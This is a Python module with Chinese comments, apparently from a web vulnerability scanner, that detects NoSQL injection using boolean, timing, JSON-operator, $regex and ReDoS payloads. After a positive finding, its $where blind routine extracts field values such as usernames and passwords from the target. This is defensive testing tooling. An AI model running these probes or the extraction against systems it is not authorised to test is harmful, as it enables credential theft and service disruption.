# -*- coding: utf-8 -*-
"""
Axiom NoSQLi Detector (NoSQL 注入检测算子)

Aimy ``tools.nosqli_detector.check`` 的高保真迁移 -- 纯检测算法迁入。
检测算法是纯逻辑 (payload + 响应文本/指示符/响应时间的判定), 物理网络 I/O 只是
外围输入来源 -- 通过注入的 ``sess`` (Axiom canonical HttpTransport 会话) 完成。
模块内部不裸用 requests、不开 socket、不 spawn 进程、不驱动浏览器、不拥有任何
OOB 监听器或并发 fan-out。

适配边界 (CONTRACTED_ADAPTATION):
  * ``tools.payload_engine.generate("nosqli", ...)`` ->
    ``axiom.oracle.detectors._nosqli_payloads`` (确定性 payload 快照; Aimy 真实
    payload 的冻结副本; 检测规则/阈值/排序不变)
  * ``tools.http_client.build_url`` -> 本地 ``build_url`` (等价实现, 纯函数)
  * ``tools.verification_oracle.ConfidenceVoter`` -> 本地确定性评分 (见下)
  * ``tools.log_utils.get_logger`` -> ``axiom.utils.logging.get_logger``
  * ``tools.settings.settings.verify_ssl`` -> 仅建默认 sess 时取 False (未使用)
  * ``requests.Timeout`` -> 本地 ``_Timeout`` 哨兵

OOB / Self-Promotion 完全切掉 (A4 统一边界):
  * 无 ``confirmed`` 自声明: 本模块最高只产出 ``confidence`` in {high, medium,
    low} (确定性评分, 对应 Axiom ``Confidence`` candidate 层级), 绝不自我声明
    ``confirmed``。``Verdict.CONFIRMED`` 仍由 ``PromotionGate.promote()`` 独占。

不变量: 检测规则 / matcher 条件 / 阈值 / 排序 / 默认参数 / 异常语义全部保持与
Aimy 一致; 不引入新 heuristic, 不引入新 false-positive 规则。
物理出口唯一: ``HttpTransport.request(...) -> ToolRequest -> CurlToolAdapter``。
"""
from __future__ import annotations

import json as _json
import re
import time
from typing import Dict, List, Optional

from axiom.utils.logging import get_logger


class _Timeout(Exception):
    """Fallback network-timeout sentinel when requests is unavailable."""


# 传输层超时哨兵：Axiom 只通过注入的 sess 出网，不依赖 requests。
_TIMEOUT = _Timeout


class _NoOpSession:
    """Minimal placeholder used only when sess is None and requests is absent.

    Axiom 生产环境应注入真实传输层会话; 此占位对象仅保证模块在无 requests 时
    仍可导入, 且 ``sess=None`` 时 fail closed (不建真实 Session, 不开网络)。
    """

    verify = False

    def get(self, url, timeout=None, **kwargs):
        raise RuntimeError("no network transport bound: inject a sess")

    def post(self, url, data=None, json=None, timeout=None, **kwargs):
        raise RuntimeError("no network transport bound: inject a sess")


from axiom.oracle.detectors._nosqli_payloads import (  # noqa: E402
    generate_nosqli_boolean,
    generate_nosqli_where_time,
    generate_nosqli_json,
    generate_nosqli_regex,
)

logger = get_logger("nosqli_detector")

NOSQLI_ERROR_PATTERNS = [
    r"MongoError", r"MongoDB", r"Uncaught MongoDB", r"ArangoError", r"arangosh",
    r"Couchbase", r"Cassandra", r"RethinkDB", r"Firebase", r"Invalid BSON",
    r"ConditionalCheckFailed", r"Cosmos\s*DB", r"FaunaDB", r"N1QL",
    r"query\s*parser", r"ValidationError", r"CastError", r"BSONObj\s*size",
    r"E11000\s*duplicate",
]

_WHERE_FIELDS = ["username", "password", "name", "email", "role", "user", "admin"]

# Catastrophic-backtracking regexes: polynomial/exponential evaluation time
# on long strings - a reliable MongoDB $regex timing oracle.
_REDOS_PATTERNS = [
    "^(?=.*a)(?=.*b)(?=.*c)(?=.*d)(?=.*e)(?=.*f)(?=.*g)(?=.*h)(?=.*i)(?=.*j).*$",
    "^(a+)+$",
    "^([a-zA-Z]+)*$",
    "^(.*){25,}$",
]
_REDOS_BENIGN = "^.*$"


def build_url(base_url: str, param: str, value: str) -> str:
    """Aimy tools.http_client.build_url 的等价实现 (纯函数, 无 I/O)。"""
    import urllib.parse
    parsed = urllib.parse.urlparse(base_url)
    query = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
    query[param] = [value]
    new_query = urllib.parse.urlencode(query, doseq=True)
    return urllib.parse.ParseResult(
        parsed.scheme, parsed.netloc, parsed.path,
        parsed.params, new_query, parsed.fragment,
    ).geturl()


def _deterministic_confidence(hits: int) -> Dict:
    """Aimy ConfidenceVoter 的确定性等价 ( capped at high / 0.95, never confirmed)。"""
    score = round(min(0.95, 0.5 + 0.15 * min(hits, 3)), 2)
    return {"confidence_score": score, "confidence": "high" if hits >= 2 else "medium"}


def _detect_redos(url: str, param: str, sess, timeout: float,
                  threshold: float = 2.0) -> Dict:
    """Time-based ReDoS detection via $regex catastrophic backtracking."""
    result = {"vulnerable": False, "type": "redos", "evidence": [], "delay": 0.0}

    def _time_regex(pattern: str) -> float:
        try:
            start_t = time.time()
            sess.post(url, json={param: {"$regex": pattern}}, timeout=timeout + 2)
            return time.time() - start_t
        except _Timeout:
            return timeout + 2.0
        except Exception:
            return 0.0

    benign_t = _time_regex(_REDOS_BENIGN)
    if benign_t >= timeout * 0.8:
        return result
    best = 0.0
    best_pattern = ""
    for pattern in _REDOS_PATTERNS:
        t = _time_regex(pattern)
        if t > best:
            best, best_pattern = t, pattern
    if best >= threshold and best >= benign_t * 2.5:
        result["vulnerable"] = True
        result["delay"] = round(best, 2)
        result["evidence"].append(
            "nosqli ReDoS: %s (%.1fs vs benign %.1fs)" % (best_pattern[:30], best, benign_t))
    return result


def _extract_where_blind(url: str, param: str, sess, timeout: float,
                         max_len: int = 16) -> list:
    """Boolean-blind extraction via a MongoDB $where JS oracle.

    POSTs {"<param>": {"$where": "<js condition>"}}; true/false conditions
    produce a response-length oracle, then binary-searches characters of
    common fields (this.<field>.charCodeAt(i) > N).
    """

    def _oracle(condition: str) -> bool:
        try:
            r = sess.post(url, json={param: {"$where": condition}}, timeout=timeout)
            return r.status_code == 200 and len(r.text) > 30
        except Exception:
            return False

    try:
        rf = sess.post(url, json={param: {"$where": "false"}}, timeout=timeout)
        rt = sess.post(url, json={param: {"$where": "true"}}, timeout=timeout)
    except Exception:
        return []
    if rf is None or rt is None:
        return []
    if len(rt.text) <= len(rf.text) + 10:
        return []
    threshold = (len(rt.text) + len(rf.text)) // 2

    def _test_gt(condition: str) -> bool:
        try:
            r = sess.post(url, json={param: {"$where": condition}}, timeout=timeout)
            return r is not None and len(r.text) > threshold
        except Exception:
            return False

    data = []
    for field in _WHERE_FIELDS:
        extracted = ""
        for pos in range(max_len):
            low, high = 32, 126
            while low <= high:
                mid = (low + high) // 2
                cond = "this.%s.charCodeAt(%d)>%d" % (field, pos, mid)
                if _test_gt(cond):
                    low = mid + 1
                else:
                    high = mid - 1
            if not (32 <= low <= 126):
                break
            ch = chr(low)
            if ch == " " and extracted.endswith(" "):
                break
            extracted += ch
        extracted = extracted.rstrip()
        if len(extracted) >= 3:
            data.append({"source": "where_blind_%s" % field, "value": extracted})
    return data


def _neutralized_len(text: str, value: str) -> int:
    """删掉被回显的注入值后再算长度：纯反射造成的长度差不是证据。"""
    import html
    import urllib.parse

    if not text:
        return 0
    # 先反转义（回显常把 `'` 编成 `&#x27;`），再用 1 字符占位符替换注入值：
    # 纯反射页面替换后长度回到基线长度，只有服务端真的改变内容才留下长度差。
    stripped = html.unescape(text)
    for variant in (value, urllib.parse.quote_plus(value), urllib.parse.quote(value)):
        if variant:
            stripped = stripped.replace(variant, "\x00")
    return len(stripped)


def check(url: str, param: str, sess: Optional[object] = None,
          timeout: float = 10.0, waf_name: Optional[str] = None) -> dict:
    """NoSQLi 检测入口 (canonical HttpTransport 注入点)。

    ``sess`` 缺省为 ``None`` 时 fail closed (_NoOpSession, 不建真实 Session)。
    物理出口唯一: ``sess.get/post(...)`` -> HttpTransport.request -> CurlToolAdapter。

    返回研究信号字典 (research signal / candidate 层级), 不含任何 canonical
    finding/promotion 字段, 不自我声明 confirmed。
    """
    if sess is None:
        # CONTRACTED_ADAPTATION: 删除 Aimy 的真实 requests.Session() fallback。
        sess = _NoOpSession()

    result = {"vulnerable": False, "type": None, "evidence": [], "payload": None,
              "confidence": "low", "confidence_score": 0.0, "confidence_votes": []}
    hits = 0

    baseline_ok = True
    try:
        r_base = sess.get(build_url(url, param, "1"), timeout=timeout)
        base_len = len(r_base.text)
        base_status = r_base.status_code
    except Exception as e:
        logger.debug("nosqli baseline: %s", e)
        baseline_ok = False
        r_base = None
        base_len = 0
        base_status = 0

    if not baseline_ok:
        # fail-closed：没有基线就不能用"长度差/状态码差"当布尔证据。
        result["baseline"] = "unavailable"
        return result
    result["baseline"] = "ok"

    # boolean axis
    bool_hits = 0
    seeds = generate_nosqli_boolean(waf_name)
    for entry in seeds:
        payload = entry["payload"]
        try:
            r = sess.get(build_url(url, param, payload), timeout=timeout)
            # 反射防护：先抹掉被回显的注入值，再比较长度与状态码。
            diff = abs(_neutralized_len(r.text, payload) - _neutralized_len(r_base.text, "1"))
            if diff > 30 or r.status_code != base_status:
                bool_hits += 1
                result["evidence"].append("nosqli: %s (%d diff)" % (payload[:25], diff))
                result["payload"] = payload
            for pat in NOSQLI_ERROR_PATTERNS:
                if re.search(pat, r.text, re.IGNORECASE):
                    result["evidence"].append("nosqli error: %s" % pat[:25])
                    result["payload"] = payload
                    bool_hits += 1
                    break
        except Exception as e:
            logger.debug("nosqli payload %s: %s", payload[:20], e)

    if bool_hits >= 2:
        hits += bool_hits
        result["vulnerable"] = True
        result["type"] = "boolean"
    elif bool_hits == 1:
        hits += bool_hits
        result["vulnerable"] = True
        result["type"] = "boolean"

    if not result["vulnerable"]:
        # time axis
        time_hits = 0
        time_seeds = generate_nosqli_where_time(waf_name)
        for entry in time_seeds:
            payload = entry["payload"]
            threshold = entry.get("threshold", 2.5)
            try:
                start_t = time.time()
                r = sess.get(build_url(url, param, payload), timeout=timeout + 2)
                elapsed = time.time() - start_t
                if elapsed >= threshold:
                    time_hits += 1
                    result["evidence"].append("nosqli time: %s (%.1fs)" % (payload[:25], elapsed))
                    result["payload"] = payload
            except Exception as e:
                logger.debug("nosqli time %s: %s", payload[:20], e)
        if time_hits >= 2:
            hits += time_hits
            result["vulnerable"] = True
            result["type"] = "time"
        elif time_hits == 1:
            hits += time_hits
            result["vulnerable"] = True
            result["type"] = "time"

    if not result["vulnerable"]:
        # json axis
        json_hits = 0
        json_seeds = generate_nosqli_json(waf_name)
        for entry in json_seeds:
            payload_raw = entry["payload"]
            try:
                r = sess.post(url, json=_json.loads(payload_raw), timeout=timeout)
                if r.status_code == 200 and len(r.text) > base_len + 10:
                    json_hits += 1
                    result["evidence"].append("nosqli json: %s" % payload_raw[:25])
                    result["payload"] = payload_raw
            except Exception as e:
                logger.debug("nosqli json: %s", e)
        if json_hits >= 1:
            hits += json_hits
            result["vulnerable"] = True
            result["type"] = "json"

    if not result["vulnerable"]:
        # regex axis
        regex_hits = 0
        regex_seeds = generate_nosqli_regex(waf_name)
        for entry in regex_seeds:
            payload = entry["payload"]
            try:
                r = sess.get(build_url(url, param, payload), timeout=timeout)
                diff = abs(len(r.text) - base_len)
                if diff > 20 or r.status_code != base_status:
                    regex_hits += 1
                    result["evidence"].append("nosqli $regex: %s (%d diff)" % (payload[:25], diff))
                    result["payload"] = payload
            except Exception as e:
                logger.debug("nosqli regex %s: %s", payload[:20], e)
        if regex_hits >= 2:
            hits += regex_hits
            result["vulnerable"] = True
            result["type"] = "regex"
        elif regex_hits == 1:
            hits += regex_hits
            result["vulnerable"] = True
            result["type"] = "regex"

    # ReDoS timing oracle via $regex catastrophic backtracking.
    if not result["vulnerable"]:
        try:
            redos = _detect_redos(url, param, sess, timeout)
            if redos["vulnerable"]:
                result["vulnerable"] = True
                result["type"] = "redos"
                result["evidence"].extend(redos["evidence"])
                result["payload"] = "redos_regex"
                hits += 1
        except Exception as e:
            logger.debug("nosqli redos: %s", e)

    # $where boolean-blind data extraction (best effort).
    if result["vulnerable"]:
        try:
            where_data = _extract_where_blind(url, param, sess, timeout)
            if where_data:
                result["where_extracted"] = where_data
                result["evidence"].append(
                    "nosqli $where blind: %s" % "; ".join(
                        "%s=%s" % (d["source"].replace("where_blind_", ""), d["value"])
                        for d in where_data[:4]))
                hits += 1
        except Exception as e:
            logger.debug("nosqli where blind: %s", e)

    if result["vulnerable"]:
        conf = _deterministic_confidence(hits)
        result["confidence"] = conf["confidence"]
        result["confidence_score"] = conf["confidence_score"]
        result["confidence_votes"] = ["nosqli_hits:%d" % hits]
    else:
        result["confidence_score"] = 0.0
        result["confidence_votes"] = []

    return result
